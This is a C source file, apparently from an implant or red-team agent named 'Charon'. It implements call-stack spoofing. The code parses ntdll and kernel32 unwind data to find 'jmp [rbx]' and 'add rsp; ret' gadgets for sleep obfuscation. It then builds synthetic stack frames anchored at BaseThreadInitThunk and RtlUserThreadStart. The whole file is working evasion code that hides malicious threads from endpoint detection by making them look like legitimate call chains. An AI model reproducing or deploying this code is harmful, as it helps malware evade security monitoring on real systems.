#include "StackSpoof.h"
#include "Globals.h"
#include "Memory.h"
#include "generated/BuildConfig.h"
#if CHARON_USE_HASH_SECTION
#include "generated/ApiHashes.h"
#endif

#define CHARON_MAX_UNWIND_CHAIN 16

SPOOF_CONFIG g_SpoofConfig = { 0 }; /* 由 StackSpoof.S 通过 .extern 引用 */

/** @brief 获取模块的 .text 节边界信息（遵循 CHARON_USE_HASH_SECTION 编译开关） */
static BOOL GetModuleTextSection(HMODULE mod, SectionInfo* outText) {
    if (!mod || !outText) {
        return FALSE;
    }
#if CHARON_USE_HASH_SECTION
    return GetSectionAddrByHash(mod, CHARON_HASH_SEC_TEXT, outText) ? TRUE : FALSE;
#else
    return GetSectionAddrByName(mod, ".text", outText) ? TRUE : FALSE;
#endif
}

/** @brief 提取模块 PE 异常目录（.pdata RUNTIME_FUNCTION 数组） */
static BOOL GetModulePdata(HMODULE mod, PRUNTIME_FUNCTION* outTable, DWORD* outCount) {
    if (!mod || !outTable || !outCount) {
        return FALSE;
    }

    PBYTE base = (PBYTE)mod;
    if (*(PWORD)base != 0x5A4D) {
        return FALSE;
    }

    PBYTE ntHeader = base + *(PDWORD)(base + 0x3C);
    if (*(PDWORD)ntHeader != 0x00004550) {
        return FALSE;
    }

    /* PE32+ Magic == 0x020B；Exception Directory 位于 OptionalHeader + 0x70 + 3 * 8 */
    if (*(PWORD)(ntHeader + 0x18) != 0x020B) {
        return FALSE;
    }

    DWORD dirRva  = *(PDWORD)(ntHeader + 0x18 + 0x70 + IMAGE_DIRECTORY_ENTRY_EXCEPTION * 8);
    DWORD dirSize = *(PDWORD)(ntHeader + 0x18 + 0x70 + IMAGE_DIRECTORY_ENTRY_EXCEPTION * 8 + 4);
    if (dirRva == 0 || dirSize < sizeof(RUNTIME_FUNCTION)) {
        return FALSE;
    }

    *outTable = (PRUNTIME_FUNCTION)(base + dirRva);
    *outCount = dirSize / (DWORD)sizeof(RUNTIME_FUNCTION);
    return TRUE;
}

/** @brief 二分查找覆盖指定 RVA 的 RUNTIME_FUNCTION 条目 */
static PRUNTIME_FUNCTION LookupRuntimeFunction(PRUNTIME_FUNCTION table, DWORD count, DWORD rva) {
    if (!table || count == 0) {
        return NULL;
    }

    DWORD low = 0;
    DWORD high = count;
    while (low < high) {
        DWORD mid = low + (high - low) / 2;
        PRUNTIME_FUNCTION rf = &table[mid];
        if (rva < rf->BeginAddress) {
            high = mid;
        } else if (rva >= rf->EndAddress) {
            low = mid + 1;
        } else {
            return rf;
        }
    }

    return NULL;
}

/**
 * @brief 解析 UNWIND_INFO（含 CHAININFO）计算函数的静态栈帧大小
 *
 * @details 拒绝使用 FrameRegister（UWOP_SET_FPREG）或 UWOP_PUSH_MACHFRAME 的函数，
 *          并要求最终栈帧大小满足 Win64 非叶函数对齐（(size & 0xF) == 8）。
 */
static BOOL CalcUnwindFrameSize(
    PBYTE             modBase,
    PRUNTIME_FUNCTION rf,
    DWORD*            outFrameSize,
    BYTE*             outPrologSize) {
    if (!modBase || !rf || !outFrameSize) {
        return FALSE;
    }
    if (rf->BeginAddress >= rf->EndAddress || rf->UnwindData == 0) {
        return FALSE;
    }

    DWORD             totalSize = 0;
    BYTE              firstProlog = 0;
    PRUNTIME_FUNCTION cur = rf;

    for (DWORD depth = 0; depth < CHARON_MAX_UNWIND_CHAIN; depth++) {
        PUNWIND_INFO info = (PUNWIND_INFO)(modBase + (cur->UnwindData & ~1UL));
        if (depth == 0) {
            firstProlog = info->SizeOfProlog;
        }
        if (info->FrameRegister != 0) {
            return FALSE;
        }

        BYTE i = 0;
        while (i < info->CountOfCodes) {
            UNWIND_CODE code = info->UnwindCode[i];
            switch (code.UnwindOp) {
            case UWOP_PUSH_NONVOL:
                totalSize += 8;
                i += 1;
                break;

            case UWOP_ALLOC_SMALL:
                totalSize += ((DWORD)code.OpInfo * 8) + 8;
                i += 1;
                break;

            case UWOP_ALLOC_LARGE:
                if (code.OpInfo == 0) {
                    if (i + 1 >= info->CountOfCodes) {
                        return FALSE;
                    }
                    totalSize += (DWORD)info->UnwindCode[i + 1].FrameOffset * 8;
                    i += 2;
                } else {
                    if (i + 2 >= info->CountOfCodes) {
                        return FALSE;
                    }
                    DWORD lowPart  = (DWORD)info->UnwindCode[i + 1].FrameOffset;
                    DWORD highPart = (DWORD)info->UnwindCode[i + 2].FrameOffset;
                    totalSize += (highPart << 16) | lowPart;
                    i += 3;
                }
                break;

            case UWOP_SAVE_NONVOL:
            case UWOP_SAVE_XMM128:
                i += 2;
                break;

            case UWOP_SAVE_NONVOL_FAR:
            case UWOP_SAVE_XMM128_FAR:
            case UWOP_SPARE_CODE:
                i += 3;
                break;

            case UWOP_EPILOG:
                i += 1;
                break;

            case UWOP_SET_FPREG:
            case UWOP_PUSH_MACHFRAME:
            default:
                return FALSE;
            }
        }

        if (!(info->Flags & UNW_FLAG_CHAININFO)) {
            break;
        }

        DWORD alignedCodes = ((DWORD)info->CountOfCodes + 1U) & ~1U;
        cur = (PRUNTIME_FUNCTION)&info->UnwindCode[alignedCodes];
        if (depth + 1 == CHARON_MAX_UNWIND_CHAIN) {
            return FALSE;
        }
    }

    if (totalSize == 0 || (totalSize & 0xF) != 8) {
        return FALSE;
    }

    *outFrameSize = totalSize;
    if (outPrologSize) {
        *outPrologSize = firstProlog;
    }
    return TRUE;
}

/** @brief 在函数 prologue 之后扫描合法 call 指令，返回紧随 call 后的返回地址 */
static BOOL FindCallAfterInFunc(
    PBYTE             modBase,
    PBYTE             textStart,
    PBYTE             textEnd,
    PRUNTIME_FUNCTION rf,
    BYTE              prologSize,
    PVOID*            outRetAddr) {
    if (!modBase || !textStart || !textEnd || !rf || !outRetAddr) {
        return FALSE;
    }

    PBYTE funcStart = modBase + rf->BeginAddress;
    PBYTE funcEnd   = modBase + rf->EndAddress;
    PBYTE scanStart = funcStart + prologSize;

    if (scanStart < textStart) {
        scanStart = textStart;
    }
    if (funcEnd > textEnd) {
        funcEnd = textEnd;
    }
    if (scanStart >= funcEnd) {
        return FALSE;
    }

    for (PBYTE p = scanStart; p + 6 <= funcEnd; p++) {
        /* 匹配 call qword ptr [rip + disp32] (FF 15 xx xx xx xx) */
        if (p[0] == 0xFF && p[1] == 0x15) {
            int32_t disp = *(int32_t*)(p + 2);
            PBYTE iatSlot = (p + 6) + disp;
            if (iatSlot >= modBase && iatSlot + sizeof(PVOID) <= textEnd + 0x200000) {
                *outRetAddr = (PVOID)(p + 6);
                return TRUE;
            }
        }
        /* 匹配 call rel32 (E8 xx xx xx xx)，校验目标落在当前 .text 节内 */
        if (p[0] == 0xE8) {
            int32_t rel = *(int32_t*)(p + 1);
            PBYTE target = (p + 5) + rel;
            if (target >= textStart && target < textEnd) {
                *outRetAddr = (PVOID)(p + 5);
                return TRUE;
            }
        }
    }

    return FALSE;
}

/** @brief 在 ntdll 中搜索满足最小栈帧容量（优先 >= 0x68 支持 12 参，回退 >= 0x38）的 jmp qword ptr [rbx] */
static BOOL FindJmpRbxFrame(HMODULE ntdllMod, PVOID* outGad, DWORD* outSize) {
    SectionInfo       ntText = { 0 };
    PRUNTIME_FUNCTION table = NULL;
    DWORD             count = 0;

    if (!GetModuleTextSection(ntdllMod, &ntText) || !GetModulePdata(ntdllMod, &table, &count)) {
        return FALSE;
    }

    PBYTE modBase   = (PBYTE)ntdllMod;
    PBYTE textStart = ntText.addr;
    PBYTE textEnd   = ntText.addr + ntText.size;
    PVOID fallbackGad  = NULL;
    DWORD fallbackSize = 0;

    for (DWORD i = 0; i < count; i++) {
        PRUNTIME_FUNCTION rf = &table[i];
        DWORD             frameSize = 0;
        BYTE              prologSize = 0;
        if (!CalcUnwindFrameSize(modBase, rf, &frameSize, &prologSize) || frameSize < 0x38) {
            continue;
        }

        PBYTE scanStart = modBase + rf->BeginAddress + prologSize;
        PBYTE scanEnd   = modBase + rf->EndAddress;
        if (scanStart < textStart) {
            scanStart = textStart;
        }
        if (scanEnd > textEnd) {
            scanEnd = textEnd;
        }

        for (PBYTE p = scanStart; p + 2 <= scanEnd; p++) {
            if (p[0] == 0xFF && p[1] == 0x23) {
                if (frameSize >= 0x68) {
                    *outGad = (PVOID)p;
                    *outSize = frameSize;
                    return TRUE;
                }
                if (!fallbackGad) {
                    fallbackGad = (PVOID)p;
                    fallbackSize = frameSize;
                }
                break;
            }
        }
    }

    if (fallbackGad) {
        *outGad = fallbackGad;
        *outSize = fallbackSize;
        return TRUE;
    }

    return FALSE;
}

/** @brief 在 ntdll .text 中搜索匹配 .pdata 帧大小的 add rsp, imm8; ret 干净尾声帧（供 SleepObf 合成栈使用） */
static BOOL FindSleepRetFrame(HMODULE ntdllMod, PVOID* outGadget, DWORD* outSize) {
    SectionInfo       ntText = { 0 };
    PRUNTIME_FUNCTION table = NULL;
    DWORD             count = 0;

    if (!GetModuleTextSection(ntdllMod, &ntText) || !GetModulePdata(ntdllMod, &table, &count)) {
        return FALSE;
    }

    PBYTE modBase   = (PBYTE)ntdllMod;
    PBYTE textStart = ntText.addr;
    PBYTE textEnd   = ntText.addr + ntText.size;

    for (DWORD i = 0; i < count; i++) {
        PRUNTIME_FUNCTION rf = &table[i];
        DWORD             frameSize = 0;
        BYTE              prologSize = 0;
        if (!CalcUnwindFrameSize(modBase, rf, &frameSize, &prologSize)) {
            continue;
        }
        if (frameSize < 0x28 || frameSize > 0x78 || (frameSize & 0xF) != 8) {
            continue;
        }

        PBYTE scanStart = modBase + rf->BeginAddress + prologSize;
        PBYTE scanEnd   = modBase + rf->EndAddress;
        if (scanStart < textStart) {
            scanStart = textStart;
        }
        if (scanEnd > textEnd) {
            scanEnd = textEnd;
        }

        for (PBYTE p = scanStart; p + 5 <= scanEnd; p++) {
            if (p[0] == 0x48 && p[1] == 0x83 && p[2] == 0xC4 && p[3] == (BYTE)frameSize && p[4] == 0xC3) {
                *outGadget = (PVOID)p;
                *outSize = frameSize;
                return TRUE;
            }
        }
    }

    return FALSE;
}

/** @brief 从指定系统模块的导出表（EAT）中收集带合法 call 返回地址的干净中间栈帧 */
static VOID CollectExportedCallFrames(
    HMODULE      mod,
    PVOID        excludeRet,
    SPOOF_FRAME* pool,
    DWORD        maxTotal,
    DWORD        maxFromMod,
    DWORD*       ioCount) {
    SectionInfo       text = { 0 };
    PRUNTIME_FUNCTION table = NULL;
    DWORD             count = 0;

    if (!mod || !pool || !ioCount || *ioCount >= maxTotal) {
        return;
    }
    if (!GetModuleTextSection(mod, &text) || !GetModulePdata(mod, &table, &count)) {
        return;
    }

    PBYTE modBase  = (PBYTE)mod;
    PBYTE ntHeader = modBase + *(PDWORD)(modBase + 0x3C);
    DWORD eatRva   = *(PDWORD)(ntHeader + 0x18 + 0x70);
    DWORD eatSize  = *(PDWORD)(ntHeader + 0x18 + 0x70 + 4);
    if (eatRva == 0 || eatSize == 0) {
        return;
    }

    PBYTE  eatDir      = modBase + eatRva;
    DWORD  numNames    = *(PDWORD)(eatDir + 0x18);
    PDWORD addrFuncs   = (PDWORD)(modBase + *(PDWORD)(eatDir + 0x1C));
    PWORD  addrOrds    = (PWORD)(modBase + *(PDWORD)(eatDir + 0x24));
    PBYTE  textStart   = text.addr;
    PBYTE  textEnd     = text.addr + text.size;
    DWORD  textRvaMin  = (DWORD)(textStart - modBase);
    DWORD  textRvaMax  = (DWORD)(textEnd - modBase);
    DWORD  added       = 0;
    DWORD  step        = numNames > 128 ? numNames / 64 : 1;

    for (DWORD i = 0; i < numNames && *ioCount < maxTotal && added < maxFromMod; i += step) {
        DWORD funcRva = addrFuncs[addrOrds[i]];
        if (funcRva >= eatRva && funcRva < eatRva + eatSize) {
            continue;
        }
        if (funcRva < textRvaMin || funcRva >= textRvaMax) {
            continue;
        }

        PRUNTIME_FUNCTION rf = LookupRuntimeFunction(table, count, funcRva);
        if (!rf || rf->BeginAddress != funcRva) {
            continue;
        }

        DWORD frameSize = 0;
        BYTE  prologSize = 0;
        if (!CalcUnwindFrameSize(modBase, rf, &frameSize, &prologSize) || frameSize < 0x28) {
            continue;
        }

        PVOID retAddr = NULL;
        if (!FindCallAfterInFunc(modBase, textStart, textEnd, rf, prologSize, &retAddr) || retAddr == excludeRet) {
            continue;
        }

        BOOL dup = FALSE;
        for (DWORD j = 0; j < *ioCount; j++) {
            if (pool[j].RetAddr == retAddr) {
                dup = TRUE;
                break;
            }
        }
        if (!dup) {
            pool[*ioCount].RetAddr = retAddr;
            pool[*ioCount].FrameSize = frameSize;
            (*ioCount)++;
            added++;
        }
    }
}

/** @brief 从指定系统模块收集多个带合法 call 返回地址的干净中间栈帧（回退路径） */
static VOID CollectCleanCallFrames(
    HMODULE      mod,
    PVOID        excludeRet,
    SPOOF_FRAME* pool,
    DWORD        maxTotal,
    DWORD        maxFromMod,
    DWORD*       ioCount) {
    SectionInfo       text = { 0 };
    PRUNTIME_FUNCTION table = NULL;
    DWORD             count = 0;

    if (!pool || !ioCount || *ioCount >= maxTotal) {
        return;
    }
    if (!GetModuleTextSection(mod, &text) || !GetModulePdata(mod, &table, &count)) {
        return;
    }

    PBYTE modBase   = (PBYTE)mod;
    PBYTE textStart = text.addr;
    PBYTE textEnd   = text.addr + text.size;
    DWORD added     = 0;
    DWORD step      = count > 64 ? count / 32 : 1;

    for (DWORD i = 0; i < count && *ioCount < maxTotal && added < maxFromMod; i += step) {
        PRUNTIME_FUNCTION rf = &table[i];
        DWORD             frameSize = 0;
        BYTE              prologSize = 0;
        if (!CalcUnwindFrameSize(modBase, rf, &frameSize, &prologSize) || frameSize < 0x28) {
            continue;
        }

        PVOID retAddr = NULL;
        if (FindCallAfterInFunc(modBase, textStart, textEnd, rf, prologSize, &retAddr) && retAddr != excludeRet) {
            pool[*ioCount].RetAddr = retAddr;
            pool[*ioCount].FrameSize = frameSize;
            (*ioCount)++;
            added++;
        }
    }
}

/** @brief 解析锚点函数（BaseThreadInitThunk / RtlUserThreadStart）的栈帧大小与 call 返回点 */
static BOOL ResolveAnchorFrame(HMODULE mod, PVOID funcAddr, PVOID* outRet, DWORD* outSize) {
    if (!mod || !funcAddr || !outRet || !outSize) {
        return FALSE;
    }

    SectionInfo       text = { 0 };
    PRUNTIME_FUNCTION table = NULL;
    DWORD             count = 0;
    if (!GetModuleTextSection(mod, &text) || !GetModulePdata(mod, &table, &count)) {
        return FALSE;
    }

    PBYTE modBase = (PBYTE)mod;
    DWORD rva = (DWORD)((PBYTE)funcAddr - modBase);
    PRUNTIME_FUNCTION rf = LookupRuntimeFunction(table, count, rva);
    if (!rf) {
        return FALSE;
    }

    DWORD frameSize = 0;
    BYTE  prologSize = 0;
    if (!CalcUnwindFrameSize(modBase, rf, &frameSize, &prologSize)) {
        return FALSE;
    }

    return FindCallAfterInFunc(modBase, text.addr, text.addr + text.size, rf, prologSize, outRet)
        ? (*outSize = frameSize, TRUE)
        : FALSE;
}

/**
 * @brief 初始化 Moonwalk 合成栈帧配置（解析系统模块 .pdata / UNWIND_INFO）
 *
 * @return BOOL  全部合成帧与 Gadget 解析成功返回 TRUE，否则返回 FALSE
 */
BOOL InitSpoofConfig(VOID) {
    if (*(volatile PVOID*)&g_SpoofConfig.GadJmpRbx != NULL) {
        return TRUE;
    }

    SPOOF_CONFIG cfg = { 0 };

    if (!FindJmpRbxFrame(pNtdll, &cfg.GadJmpRbx, &cfg.GadFrameSize)) {
        return FALSE;
    }
    if (!FindSleepRetFrame(pNtdll, &cfg.SleepRetGadget, &cfg.SleepFrameSize)) {
        return FALSE;
    }
    if (!ResolveAnchorFrame(pKernel32, (PVOID)API.BaseThreadInitThunk, &cfg.BaseThreadRet, &cfg.BaseThreadSize)) {
        return FALSE;
    }
    if (!ResolveAnchorFrame(pNtdll, (PVOID)API.RtlUserThreadStart, &cfg.RtlThreadRet, &cfg.RtlThreadSize)) {
        return FALSE;
    }

    CollectExportedCallFrames(pKernel32, cfg.BaseThreadRet, cfg.Frame1Pool, CHARON_SPOOF_POOL_SIZE, 4, &cfg.Frame1PoolCount);
    CollectExportedCallFrames(pNtdll, cfg.RtlThreadRet, cfg.Frame1Pool, CHARON_SPOOF_POOL_SIZE, 4, &cfg.Frame1PoolCount);
    if (cfg.Frame1PoolCount == 0) {
        CollectCleanCallFrames(pKernel32, cfg.BaseThreadRet, cfg.Frame1Pool, CHARON_SPOOF_POOL_SIZE, 4, &cfg.Frame1PoolCount);
        CollectCleanCallFrames(pNtdll, cfg.RtlThreadRet, cfg.Frame1Pool, CHARON_SPOOF_POOL_SIZE, 4, &cfg.Frame1PoolCount);
    }
    if (cfg.Frame1PoolCount == 0) {
        return FALSE;
    }

    cfg.Frame1RetAddr = cfg.Frame1Pool[0].RetAddr;
    cfg.Frame1Size    = cfg.Frame1Pool[0].FrameSize;

    /* 先写入全部配置与候选池字段，再通过内存屏障原子发布 GadJmpRbx */
    g_SpoofConfig.GadFrameSize    = cfg.GadFrameSize;
    g_SpoofConfig.Frame1RetAddr   = cfg.Frame1RetAddr;
    g_SpoofConfig.Frame1Size      = cfg.Frame1Size;
    g_SpoofConfig.BaseThreadRet   = cfg.BaseThreadRet;
    g_SpoofConfig.BaseThreadSize  = cfg.BaseThreadSize;
    g_SpoofConfig.RtlThreadRet    = cfg.RtlThreadRet;
    g_SpoofConfig.RtlThreadSize   = cfg.RtlThreadSize;
    g_SpoofConfig.Frame1PoolCount = cfg.Frame1PoolCount;
    for (DWORD i = 0; i < CHARON_SPOOF_POOL_SIZE; i++) {
        g_SpoofConfig.Frame1Pool[i] = cfg.Frame1Pool[i];
    }
    g_SpoofConfig.SleepRetGadget = cfg.SleepRetGadget;
    g_SpoofConfig.SleepFrameSize = cfg.SleepFrameSize;
    _WriteBarrier();
    *(volatile PVOID*)&g_SpoofConfig.GadJmpRbx = cfg.GadJmpRbx;

    return TRUE;
}

/**
 * @brief 初始化并返回 ntdll .text 节中的 jmp qword ptr [rbx] gadget 地址
 *
 * @return PVOID  成功返回 gadget 地址，失败返回 NULL
 */
PVOID InitSpoofGadget(VOID) {
    if (!InitSpoofConfig()) {
        return NULL;
    }
    return g_SpoofConfig.GadJmpRbx;
}